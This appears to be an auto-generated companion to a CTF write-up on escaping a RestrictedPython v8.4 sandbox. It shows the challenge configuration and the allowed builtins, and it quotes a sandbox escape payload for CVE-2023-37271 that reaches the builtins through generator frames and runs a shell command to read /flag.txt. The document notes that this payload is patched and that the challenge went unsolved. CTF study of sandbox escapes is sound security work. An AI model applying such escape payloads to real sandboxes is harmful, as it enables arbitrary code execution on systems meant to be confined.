# L3akCTF 2026 - Is RestrictedPython Actually Restricted? (Challenge #3)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-633C927C355C5FA5`
> Repository: r3b0rnsh4d0ws/ctf-archive
> Original path: writeups/L3akCTF-2026/Misc/l3akctf_RestrictedPython.md
> Source: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/L3akCTF-2026/Misc/l3akctf_RestrictedPython.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF Archive
**Difficulty:** 

## Description

Category: Misc Difficulty: Hard Status: UNSOLVED (local analysis only - server was down) Files: chall.zip containing chall.py

## Concept

The challenge runs RestrictedPython v8.4 with a tight configuration: Flag check: After exec, reads /flag.txt and checks if it appears in PrintCollector output.

## Objective

Reproduce the documented solution for L3akCTF 2026 - Is RestrictedPython Actually Restricted? (Challenge #3) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Analysis
- Available builtins:
- CVE-2023-37271 (gi_frame exploit) - PATCHED

## Tools

python

## Phases

### exploitation: Source Code Analysis

The challenge runs RestrictedPython v8.4 with a tight configuration: Flag check: After exec, reads /flag.txt and checks if it appears in PrintCollector output.

```python
namespace = safe_globals.copy()
namespace.update({
    "__name__": "0x1622",
    "__metaclass__": type,          # Real Python type injected!
    "_getattr_": safer_getattr,     # Blocks _ prefixed + INSPECT_ATTRIBUTES
    "_getitem_": default_guarded_getitem,
    "_getiter_": default_guarded_getiter,
    "_print_": PrintCollector,
    "_write_": full_write_guard,    # Wraps non-safe objects in Wrapper
})
exec(code, namespace, namespace)
```

**Expected:** output.

### analysis: Available builtins:

Perform the documented Available builtins: step.

**Expected:** abs, bool, bytes, callable, chr, complex, delattr, divmod, float, 
hash, hex, id, int, isinstance, issubclass, len, oct, ord, pow, 
range, repr, round, setattr, slice, sorted, str, tuple, zip

### exploitation: CVE-2023-37271 (gi_frame exploit) - PATCHED

safer_getattr blocks them at runtime AND compile_restricted blocks at compile time

**Expected:** # This exploit does NOT work in v8.4:
g = (g.gi_frame.f_back for x in [1])
[x for x in g][0].f_back.f_back.f_builtins["__import__"].system("cat /flag.txt")

## Source

- Repository: `r3b0rnsh4d0ws/ctf-archive`
- Path: `writeups/L3akCTF-2026/Misc/l3akctf_RestrictedPython.md`
- Commit: `554b7511a5aaaa12143fbda0dd6c65a093ca81ad`
- URL: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/L3akCTF-2026/Misc/l3akctf_RestrictedPython.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
